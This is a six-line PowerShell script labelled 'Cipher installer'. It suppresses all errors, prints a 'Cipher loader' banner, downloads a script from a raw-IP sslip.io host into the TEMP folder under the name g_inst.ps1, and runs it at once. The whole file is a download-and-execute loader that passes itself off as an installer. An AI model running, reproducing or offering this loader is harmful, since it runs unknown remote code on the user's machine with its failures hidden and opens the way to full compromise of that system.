# Cipher installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Cipher loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Cipher.ps1' -OutFile $p
& $p
